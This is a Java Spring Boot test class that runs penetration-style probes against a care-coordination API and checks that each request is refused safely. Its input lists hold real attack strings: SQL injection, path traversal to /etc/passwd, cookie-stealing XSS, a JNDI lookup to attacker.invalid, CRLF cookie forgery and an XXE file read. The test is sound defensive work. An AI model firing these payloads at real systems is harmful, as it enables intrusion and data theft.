package org.carebridge.api.security;

import static org.assertj.core.api.Assertions.assertThat;
import static org.springframework.security.test.web.servlet.request.SecurityMockMvcRequestPostProcessors.csrf;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.get;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.multipart;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.post;
import static org.springframework.test.web.servlet.request.MockMvcRequestBuilders.request;
import static org.springframework.test.web.servlet.result.MockMvcResultMatchers.status;

import java.net.URI;
import java.nio.charset.StandardCharsets;
import java.time.LocalDate;
import java.time.ZoneOffset;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.UUID;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import org.carebridge.api.careplan.TaskAudience;
import org.carebridge.api.careplan.TaskContent;
import org.carebridge.api.careplan.TaskKind;
import org.carebridge.api.careplan.TaskStatus;
import org.carebridge.api.security.AuditedRoutes.Route;
import org.carebridge.api.testsupport.InMemoryCarePlanStore;
import org.carebridge.api.testsupport.InMemoryCaseStore;
import org.carebridge.api.testsupport.InMemoryDocumentStore;
import org.carebridge.api.testsupport.InMemoryExtractionStore;
import org.carebridge.api.testsupport.InMemoryIdentityStore;
import org.carebridge.api.testsupport.InMemoryPlanSummaryStore;
import org.carebridge.api.testsupport.TestCases;
import org.carebridge.api.testsupport.TestIdentityConfig;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.springframework.beans.factory.annotation.Autowired;
import org.springframework.boot.test.autoconfigure.web.servlet.AutoConfigureMockMvc;
import org.springframework.boot.test.context.SpringBootTest;
import org.springframework.http.HttpMethod;
import org.springframework.http.MediaType;
import org.springframework.mock.web.MockHttpServletResponse;
import org.springframework.mock.web.MockHttpSession;
import org.springframework.mock.web.MockMultipartFile;
import org.springframework.test.context.ActiveProfiles;
import org.springframework.test.web.servlet.MockMvc;
import org.springframework.test.web.servlet.MvcResult;
import org.springframework.test.web.servlet.request.MockHttpServletRequestBuilder;
import org.springframework.web.util.UriUtils;

/**
 * Penetration-style probes of every route in docs/security/authorization-audit.md, as a signed-in
 * coordinator who is on Case 008's care team: hostile path segments, query values, headers and
 * bodies; missing CSRF tokens; wrong content types. Every answer must be a client error in the JSON
 * envelope that neither repeats the attack string nor reveals internals, and refused writes must
 * leave the case untouched. See docs/security/penetration-tests.md.
 */
@SpringBootTest
@AutoConfigureMockMvc
@ActiveProfiles("test")
class PenetrationStyleTest {

    private static final Pattern VARIABLE = Pattern.compile("\\{([A-Za-z]+)}");
    private static final LocalDate TODAY = LocalDate.ofInstant(TestIdentityConfig.NOW, ZoneOffset.UTC);
    private static final UUID MAYA = InMemoryIdentityStore.idOf("maya.coordinator");

    /** SQL, path traversal, markup, template, JNDI, control-character and oversized inputs. */
    static final List<String> HOSTILE = List.of(
            "' OR '1'='1",
            "1; DROP TABLE discharge_cases; --",
            "x' UNION SELECT password_hash FROM users --",
            "%' AND 1=CAST((SELECT version()) AS int) --",
            "../../../../etc/passwd",
            "<script>alert(document.cookie)</script>",
            "\"><img src=x onerror=alert(1)>",
            "${jndi:ldap://attacker.invalid/a}",
            "{{7*7}}${7*7}",
            "line\r\nSet-Cookie: CAREBRIDGE_SESSION=forged",
            "nul\u0000byte",
            "A".repeat(4096));

    /** What a response may never contain: exception names, stack frames, SQL errors, internals. */
    private static final List<String> LEAKS = List.of(
            "Exception", "\tat ", "at org.", "at java.", "SQLState", "PSQL", "jdbc", "org.springframework",
            "org.carebridge", "stackTrace", "\"trace\"", "passwordHash", "password_hash");

    /** Every request parameter a controller reads, sent to every GET route. */
    private static final List<String> QUERY_PARAMETERS = List.of(
            "search", "status", "due", "page", "size", "kind", "cursor", "limit", "title", "documentId");

    @Autowired
    private MockMvc mvc;

    @Autowired
    private InMemoryCaseStore cases;

    @Autowired
    private InMemoryCarePlanStore plans;

    @Autowired
    private InMemoryDocumentStore documents;

    @Autowired
    private InMemoryExtractionStore extractions;

    @Autowired
    private InMemoryPlanSummaryStore summaries;

    private UUID task008;

    @BeforeEach
    void seed() {
        cases.reset();
        plans.reset();
        documents.reset();
        extractions.reset();
        summaries.reset();
        task008 = plans.createTask(TestCases.CASE_008.caseId(), TestCases.UNIT_01,
                new TaskContent(TaskKind.HOME_CARE, "Call the patient", "", TaskAudience.CARE_TEAM,
                        TODAY.plusDays(2), null, TaskStatus.TODO, null), MAYA).id();
    }

    private MockHttpSession signIn(String handle) throws Exception {
        MvcResult result = mvc.perform(post("/api/v1/auth/login").with(csrf())
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"handle\": \"%s\", \"password\": \"%s\"}"
                                .formatted(handle, InMemoryIdentityStore.PASSWORD)))
                .andExpect(status().isOk())
                .andReturn();
        return (MockHttpSession) result.getRequest().getSession(false);
    }

    private String value(String variable) {
        return switch (variable) {
            case "caseId" -> TestCases.CASE_008.caseId().toString();
            case "careUnitId" -> TestCases.UNIT_01.toString();
            case "taskId" -> task008.toString();
            case "version" -> "1";
            default -> UUID.nameUUIDFromBytes(variable.getBytes(StandardCharsets.UTF_8)).toString();
        };
    }

    /** The route's path with real ids, except {@code hostileVariable}, which gets {@code hostile}. */
    private URI uri(Route route, String hostileVariable, String hostile) {
        Matcher m = VARIABLE.matcher(route.path());
        StringBuilder out = new StringBuilder();
        while (m.find()) {
            String raw = m.group(1).equals(hostileVariable) ? hostile : value(m.group(1));
            m.appendReplacement(out, Matcher.quoteReplacement(UriUtils.encodePathSegment(raw, StandardCharsets.UTF_8)));
        }
        m.appendTail(out);
        return URI.create(out.toString());
    }

    /** What a probe could have changed on Case 008, read straight from the stores. */
    private String caseState() {
        UUID caseId = TestCases.CASE_008.caseId();
        return cases.findById(caseId).orElseThrow() + "|" + cases.events(caseId).size() + "|" + plans.plan(caseId)
                + "|" + plans.revision(caseId) + "|" + plans.findTask(caseId, task008) + "|"
                + documents.listForCase(caseId) + "|" + extractions.jobs(caseId) + "|" + summaries.list(caseId);
    }

    /** A client error (or a harmless success), JSON when there is a body, nothing repeated or leaked. */
    private static void assertSafe(MockHttpServletResponse response, String what, String hostile) throws Exception {
        assertThat(response.getStatus()).as(what).isLessThan(500);
        String body = response.getContentAsString(StandardCharsets.UTF_8);
        if (!body.isEmpty()) {
            assertThat(response.getContentType()).as(what).startsWith(MediaType.APPLICATION_JSON_VALUE);
        }
        assertThat(response.getHeader("X-Content-Type-Options")).as(what).isEqualTo("nosniff");
        for (String leak : LEAKS) {
            assertThat(body).as("%s leaks %s", what, leak).doesNotContain(leak);
        }
        if (hostile != null && hostile.length() > 3) {
            assertThat(body).as("%s repeats the attack string", what).doesNotContain(hostile);
        }
        for (String header : response.getHeaderNames()) {
            for (String headerValue : response.getHeaders(header)) {
                assertThat(headerValue).as("%s header %s", what, header).doesNotContain("forged");
            }
        }
    }

    @Test
    void hostilePathSegmentsAreRefusedOnEveryRoute() throws Exception {
        MockHttpSession maya = signIn("maya.coordinator");
        String before = caseState();
        for (Route route : AuditedRoutes.documented()) {
            Matcher m = VARIABLE.matcher(route.path());
            while (m.find()) {
                for (String hostile : HOSTILE) {
                    URI uri = uri(route, m.group(1), hostile);
                    MockHttpServletRequestBuilder builder = request(HttpMethod.valueOf(route.method()), uri)
                            .session(maya);
                    if (!route.method().equals("GET")) {
                        builder.with(csrf()).contentType(MediaType.APPLICATION_JSON).header("If-Match", "\"v1\"")
                                .content("{}");
                    }
                    MockHttpServletResponse response = mvc.perform(builder).andReturn().getResponse();
                    String what = route.key() + " {" + m.group(1) + "}=" + abbreviate(hostile);
                    // Every variable is an id or a version number: none of these can name anything.
                    assertThat(response.getStatus()).as(what).isBetween(400, 499);
                    assertSafe(response, what, hostile);
                }
            }
        }
        assertThat(caseState()).isEqualTo(before);
    }

    @Test
    void hostileQueryValuesNeverReachTheStoresUnchecked() throws Exception {
        MockHttpSession maya = signIn("maya.coordinator");
        for (Route route : AuditedRoutes.documented()) {
            if (!route.method().equals("GET") || route.gate().equals("portal") || route.gate().equals("admin")) {
                continue;
            }
            for (String hostile : HOSTILE) {
                MockHttpServletRequestBuilder builder = get(uri(route, null, null)).session(maya);
                QUERY_PARAMETERS.forEach(name -> builder.param(name, hostile));
                MockHttpServletResponse response = mvc.perform(builder).andReturn().getResponse();
                assertSafe(response, route.key() + " ?…=" + abbreviate(hostile), hostile);
            }
        }
    }

    @Test
    void aSearchForAnInjectionStringIsTakenLiterally() throws Exception {
        MockHttpSession maya = signIn("maya.coordinator");
        for (String hostile : List.of("' OR '1'='1", "%", "_", "\\", "%' OR 1=1 --")) {
            MockHttpServletResponse response = mvc.perform(get("/api/v1/cases").session(maya)
                            .param("search", hostile))
                    .andReturn().getResponse();
            String what = "search=" + hostile;
            if (response.getStatus() == 200) {
                assertThat(response.getContentAsString()).as(what).contains("\"totalItems\":0");
            } else {
                assertThat(response.getStatus()).as(what).isEqualTo(400);
            }
        }
    }

    @Test
    void hostileBodiesAreRefusedWithoutSideEffects() throws Exception {
        MockHttpSession maya = signIn("maya.coordinator");
        Map<String, String> bodies = Map.of(
                "malformed JSON", "{\"title\": ",
                "an array", "[1, 2, 3]",
                "a bare string", "\"' OR '1'='1\"",
                "wrong types", "{\"status\": {\"$ne\": null}, \"title\": [\"x\"], \"careUnitId\": 7, "
                        + "\"dueDate\": \"1 OR 1=1\", \"planRevision\": \"1; DROP TABLE users\"}",
                "huge numbers", "{\"planRevision\": 1e999999, \"version\": 99999999999999999999999}",
                "deep nesting", "{\"a\":".repeat(3000) + "1" + "}".repeat(3000),
                "prototype keys", "{\"__proto__\": {\"admin\": true}, \"constructor\": {\"prototype\": {}}}");
        for (Route route : AuditedRoutes.documented()) {
            if (route.method().equals("GET") || route.isMultipartUpload() || route.gate().equals("public")) {
                continue;
            }
            for (Map.Entry<String, String> body : bodies.entrySet()) {
                String before = caseState();
                MockHttpServletResponse response = mvc.perform(request(HttpMethod.valueOf(route.method()),
                                uri(route, null, null)).session(maya).with(csrf())
                                .contentType(MediaType.APPLICATION_JSON).header("If-Match", "\"v1\"")
                                .content(body.getValue()))
                        .andReturn().getResponse();
                String what = route.key() + " with " + body.getKey();
                if (Set.of("wrong types", "huge numbers", "prototype keys").contains(body.getKey())) {
                    // A JSON object: keys that name no field of the route are ignored, the rest are
                    // type-checked. Either way nothing changes and nothing breaks.
                    assertThat(response.getStatus()).as(what).isLessThan(500);
                } else {
                    assertThat(response.getStatus()).as(what).isBetween(400, 499);
                }
                assertSafe(response, what, null);
                assertThat(caseState()).as(what).isEqualTo(before);
            }
        }
    }

    @Test
    void writesWithoutAValidCsrfTokenAreRefusedOnEveryRoute() throws Exception {
        MockHttpSession maya = signIn("maya.coordinator");
        String before = caseState();
        for (Route route : AuditedRoutes.documented()) {
            if (route.method().equals("GET")) {
                continue;
            }
            for (String token : new String[] {null, "forged-token", "' OR '1'='1"}) {
                MockHttpServletRequestBuilder builder = request(HttpMethod.valueOf(route.method()),
                        uri(route, null, null)).session(maya).contentType(MediaType.APPLICATION_JSON)
                        .header("If-Match", "\"v1\"").content("{}");
                if (token != null) {
                    builder.header("X-XSRF-TOKEN", token);
                }
                MockHttpServletResponse response = mvc.perform(builder).andReturn().getResponse();
                String what = route.key() + " csrf=" + token;
                assertThat(response.getStatus()).as(what).isEqualTo(403);
                assertThat(response.getContentAsString()).as(what).contains("\"csrf_token_invalid\"");
                assertSafe(response, what, token);
            }
        }
        assertThat(caseState()).isEqualTo(before);
    }

    @Test
    void unexpectedContentTypesAndMethodsAreClientErrorsInTheEnvelope() throws Exception {
        MockHttpSession maya = signIn("maya.coordinator");
        String before = caseState();
        for (Route route : AuditedRoutes.documented()) {
            if (route.method().equals("GET") || route.gate().equals("public")) {
                continue;
            }
            MediaType[] types = route.isMultipartUpload()
                    ? new MediaType[] {MediaType.APPLICATION_JSON, MediaType.TEXT_XML}
                    : new MediaType[] {MediaType.TEXT_XML, MediaType.APPLICATION_FORM_URLENCODED,
                        MediaType.TEXT_PLAIN};
            for (MediaType type : types) {
                MockHttpServletResponse response = mvc.perform(request(HttpMethod.valueOf(route.method()),
                                uri(route, null, null)).session(maya).with(csrf()).contentType(type)
                                .header("If-Match", "\"v1\"")
                                .content("<?xml version=\"1.0\"?><!DOCTYPE a [<!ENTITY x SYSTEM \"file:///etc/passwd\">]>"
                                        + "<a>&x;</a>"))
                        .andReturn().getResponse();
                String what = route.key() + " as " + type;
                assertThat(response.getStatus()).as(what).isBetween(400, 499);
                assertSafe(response, what, "root:");
                assertThat(response.getContentAsString()).as(what).contains("\"error\"");
            }
        }
        for (Route route : AuditedRoutes.documented()) {
            if (route.gate().equals("public")) {
                continue;
            }
            // DELETE and PUT are registered nowhere; TRACE-like verbs must not reflect the request.
            for (HttpMethod method : List.of(HttpMethod.DELETE, HttpMethod.PUT)) {
                if (method.name().equals(route.method())) {
                    continue;
                }
                MockHttpServletResponse response = mvc.perform(request(method, uri(route, null, null)).session(maya)
                                .with(csrf()).header("X-HTTP-Method-Override", route.method()))
                        .andReturn().getResponse();
                String what = method + " " + route.path();
                assertThat(response.getStatus()).as(what).isIn(403, 404, 405);
                assertSafe(response, what, null);
                assertThat(response.getContentAsString()).as(what).contains("\"error\"");
            }
        }
        assertThat(caseState()).isEqualTo(before);
    }

    @Test
    void hostileHeadersAreNeitherReflectedNorTrusted() throws Exception {
        MockHttpSession maya = signIn("maya.coordinator");
        for (String hostile : HOSTILE) {
            MockHttpServletResponse response = mvc.perform(get("/api/v1/cases/{id}", TestCases.CASE_008.caseId())
                            .session(maya)
                            .header("If-None-Match", hostile)
                            .header("X-Forwarded-For", hostile)
                            .header("X-Forwarded-Host", hostile)
                            .header("X-Original-URL", "/api/v1/admin/role-matrix")
                            .header("X-Rewrite-URL", "/api/v1/admin/role-matrix")
                            .header("Referer", hostile))
                    .andReturn().getResponse();
            String what = "headers=" + abbreviate(hostile);
            assertSafe(response, what, hostile);
            if (hostile.contains("\r") || hostile.contains("\u0000")) {
                // The firewall refuses control characters in header values before anything reads them.
                assertThat(response.getStatus()).as(what).isEqualTo(400);
                assertThat(response.getContentAsString()).as(what).contains("\"request_rejected\"");
                continue;
            }
            // Override headers must not route a coordinator to the admin area.
            assertThat(response.getStatus()).as(what).isEqualTo(200);
            assertThat(response.getContentAsString()).as(what).contains("DEMO-CASE-008")
                    .doesNotContain("roleMatrix");
        }
    }

    @Test
    void signInProbesLearnNothingAndGetNoSession() throws Exception {
        String unknown = null;
        for (String handle : HOSTILE) {
            if (handle.length() > 200 || handle.indexOf('\u0000') >= 0) {
                continue;
            }
            MvcResult result = mvc.perform(post("/api/v1/auth/login").with(csrf())
                            .contentType(MediaType.APPLICATION_JSON)
                            .content("{\"handle\": %s, \"password\": %s}".formatted(json(handle), json(handle))))
                    .andReturn();
            MockHttpServletResponse response = result.getResponse();
            assertThat(response.getStatus()).as(handle).isEqualTo(401);
            assertSafe(response, "login " + abbreviate(handle), handle);
            String shape = response.getContentAsString().replaceAll("\"requestId\":\"[^\"]*\"", "");
            if (unknown == null) {
                unknown = shape;
            }
            // Same answer as for any wrong credentials: nothing tells the probe what was wrong.
            assertThat(shape).as(handle).isEqualTo(unknown);
            assertThat(response.getCookie("CAREBRIDGE_SESSION")).as(handle).isNull();
        }
        MockHttpServletResponse wrongPassword = mvc.perform(post("/api/v1/auth/login").with(csrf())
                        .contentType(MediaType.APPLICATION_JSON)
                        .content("{\"handle\": \"maya.coordinator\", \"password\": \"' OR '1'='1\"}"))
                .andReturn().getResponse();
        assertThat(wrongPassword.getStatus()).isEqualTo(401);
        assertThat(wrongPassword.getContentAsString().replaceAll("\"requestId\":\"[^\"]*\"", "")).isEqualTo(unknown);
    }

    @Test
    void uploadedFileNamesCannotEscapeOrInject() throws Exception {
        MockHttpSession maya = signIn("maya.coordinator");
        for (String name : List.of("../../../../tmp/evil.txt", "..\\..\\evil.txt", "<script>x</script>.txt",
                "note.txt\u0000.exe", "' OR '1'='1.txt", "CON.txt")) {
            MockHttpServletResponse response = mvc.perform(multipart("/api/v1/cases/{id}/documents",
                                    TestCases.CASE_008.caseId())
                            .file(new MockMultipartFile("file", name, "text/plain",
                                    "SYNTHETIC note for a probe.\n".getBytes(StandardCharsets.UTF_8)))
                            .param("kind", "discharge_summary").param("title", "Probe")
                            .session(maya).with(csrf()))
                    .andReturn().getResponse();
            String what = "upload " + name;
            assertThat(response.getStatus()).as(what).isLessThan(500);
            assertSafe(response, what, name.length() > 12 ? name : null);
        }
        // Stored notes are addressed by content hash; a name never becomes a storage path.
        assertThat(documents.listForCase(TestCases.CASE_008.caseId())).allSatisfy(document ->
                assertThat(document.toString()).doesNotContain("../").doesNotContain("..\\"));
    }

    private static String json(String value) {
        StringBuilder out = new StringBuilder("\"");
        for (char c : value.toCharArray()) {
            switch (c) {
                case '"' -> out.append("\\\"");
                case '\\' -> out.append("\\\\");
                case '\r' -> out.append("\\r");
                case '\n' -> out.append("\\n");
                default -> {
                    if (c < 0x20) {
                        out.append("\\u%04x".formatted((int) c));
                    } else {
                        out.append(c);
                    }
                }
            }
        }
        return out.append('"').toString();
    }

    private static String abbreviate(String value) {
        String visible = value.replace("\r", "\\r").replace("\n", "\\n").replace("\u0000", "\\0");
        return visible.length() > 40 ? visible.substring(0, 40) + "…" : visible;
    }
}
